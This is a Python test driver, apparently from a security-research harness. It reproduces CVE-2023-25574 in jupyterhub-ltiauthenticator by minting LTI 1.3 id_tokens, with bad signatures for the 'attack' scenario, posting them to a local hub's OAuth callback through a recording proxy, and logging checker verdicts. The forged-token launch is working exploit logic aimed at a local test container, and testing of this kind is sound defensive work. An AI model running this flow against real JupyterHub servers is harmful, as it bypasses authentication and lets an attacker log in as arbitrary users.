#!/usr/bin/env python3
"""GHSA-mcgx-2gcr-p3hp (CVE-2023-25574) jupyterhub-ltiauthenticator LTI 1.3 id_token signature.
Affected 1.3.0 (jwt_verify_and_decode called with verify=False -> no signature check); functional
signature-validating fix 1.5.1 (the advisory's named patch 1.4.0 REMOVED LTI 1.3 entirely, see
CASE.md). The LTI launch id_token is presented as the `id_token` form param to /hub/oauth_callback;
R5 (signature) is the discriminator. Attack = reconstruction (**): a bad-signature id_token. The hub
runs in container msc-rs-tokrest-jhub; this driver drives the launch and records via the MSC proxy.
"""
import os, sys, json, time, urllib.request, urllib.parse, http.cookiejar
HERE = os.path.dirname(os.path.abspath(__file__)); sys.path.insert(0, HERE)
import h

BASE = 'http://localhost:13171'
LOGIN_PATH = os.environ.get('LOGIN_PATH', '/hub/oauth_login')
CALLBACK_PATH = os.environ.get('CALLBACK_PATH', '/hub/oauth_callback')
UA = 13160
MODEL = os.path.join(HERE, 'model_jhub.json')
ISS = 'http://host.docker.internal:13150'
AUD = 'jhub-client'

def ci(headers): return {k.lower(): v for k, v in headers}

def login_get_state(cj):
    class N(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a, **k): return None
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), N())
    d = urllib.parse.urlencode({'iss': ISS, 'login_hint': 'u1', 'target_link_uri': BASE + '/hub',
                                'lti_message_hint': 'h', 'client_id': AUD}).encode()
    r = urllib.request.Request(BASE + LOGIN_PATH, data=d, method='POST',
                               headers={'Content-Type': 'application/x-www-form-urlencoded'})
    try:
        x = op.open(r); hd = ci(x.getheaders())
    except urllib.error.HTTPError as e:
        hd = ci(e.getheaders())
    q = urllib.parse.parse_qs(urllib.parse.urlparse(hd['location']).query)
    return q['state'][0], q['nonce'][0]

def mint(nonce, bad):
    now = int(time.time())
    claims = {'iss': ISS, 'aud': AUD, 'sub': 'user1', 'exp': now + 3600, 'nonce': nonce,
              'email': 'user1@example.com', 'azp': AUD,
              'https://purl.imsglobal.org/spec/lti/claim/version': '1.3.0',
              'https://purl.imsglobal.org/spec/lti/claim/deployment_id': 'dep1',
              'https://purl.imsglobal.org/spec/lti/claim/target_link_uri': BASE + '/hub',
              'https://purl.imsglobal.org/spec/lti/claim/roles': ['http://purl.imsglobal.org/vocab/lis/v2/membership#Learner'],
              'https://purl.imsglobal.org/spec/lti/claim/message_type': 'LtiResourceLinkRequest',
              'https://purl.imsglobal.org/spec/lti/claim/resource_link': {'id': 'rl1'},
              'https://purl.imsglobal.org/spec/lti/claim/context': {'id': 'c1', 'label': 'CTX', 'title': 'Course'},
              'https://purl.imsglobal.org/spec/lti/claim/tool_platform': {'guid': 'g1', 'name': 'plat'},
              'https://purl.imsglobal.org/spec/lti/claim/launch_presentation': {'document_target': 'iframe'}}
    return h.mint(claims, bad_sig=bad, port=h.IDP_PORT)

def post_callback_via_proxy(cj, tok, state, proxy):
    body = urllib.parse.urlencode({'id_token': tok, 'state': state}).encode()
    cookies = '; '.join('%s=%s' % (c.name, c.value) for c in cj)
    req = urllib.request.Request(BASE + CALLBACK_PATH, data=body, method='POST',
                                 headers={'Content-Type': 'application/x-www-form-urlencoded', 'Cookie': cookies})
    op = urllib.request.build_opener(urllib.request.ProxyHandler({'http': proxy}),
                                     type('N', (urllib.request.HTTPRedirectHandler,), {'redirect_request': lambda *a, **k: None}))
    try:
        x = op.open(req, timeout=30); return x.status
    except urllib.error.HTTPError as e:
        return e.code

def main():
    rel = sys.argv[1]; image = sys.argv[2]
    runsdir = os.path.join(HERE, 'runs-54'); os.makedirs(runsdir, exist_ok=True)
    h.write_model(MODEL, to='RS', paths=[CALLBACK_PATH], aud=[AUD], iss=[ISS],
                  keep=('R1', 'R2', 'R3', 'R4', 'R5'), served_status='3\\d\\d',
                  denied_fields=('error', 'errors', 'message'),
                  name='jupyterhub-ltiauthenticator CVE-2023-25574: LTI 1.3 id_token signature (R5)')
    for scen in ('conforming', 'attack'):
        for n in range(1, 6):
            out = os.path.join(runsdir, '%s-%s-%d' % (rel, scen, n)); os.makedirs(out, exist_ok=True)
            cj = http.cookiejar.CookieJar()
            state, nonce = login_get_state(cj)
            tok = mint(nonce, bad=(scen == 'attack'))
            h.logger_config(out, 'jhub-%s-%s-%d' % (rel, scen, n), UA, 'RS',
                            endpoints=[{'actor': 'RS', 'host': 'localhost:13171',
                                        'path': CALLBACK_PATH, 'methods': ['POST'],
                                        'contentTypes': ['application/x-www-form-urlencoded']}],
                            labels=[{'label': 'ResourceRequest', 'generic': 'Request', 'path': CALLBACK_PATH},
                                    {'label': 'ResourceResponse', 'generic': 'Response', 'path': CALLBACK_PATH}],
                            presented={'bearer': False, 'params': ['id_token'], 'actors': ['RS'], 'jwks': [h.JWKS_LOCAL]})
            px = h.Proxy(os.path.join(out, 'logger-config.json'), out, UA)
            st = post_callback_via_proxy(cj, tok, state, px.proxy)
            px.stop()
            h.scrub(out, [tok])
            h.run_checker(out, MODEL)
            vs, codes = h.verdict(out, 'R6')
            json.dump({'release': rel, 'scenario': scen, 'run': n, 'http_status': st, 'image': image,
                       'lti_version': rel, 'token_claims_sig': 'bad' if scen == 'attack' else 'good',
                       'R6': vs, 'violations': codes, 'jar_sha256': h.jar_sha(),
                       'jar_commit': '74edc8e0'}, open(os.path.join(out, 'result.json'), 'w'), indent=1)
            print(rel, scen, n, '-> HTTP', st, '| R6', vs, '|', codes)

if __name__ == '__main__':
    main()
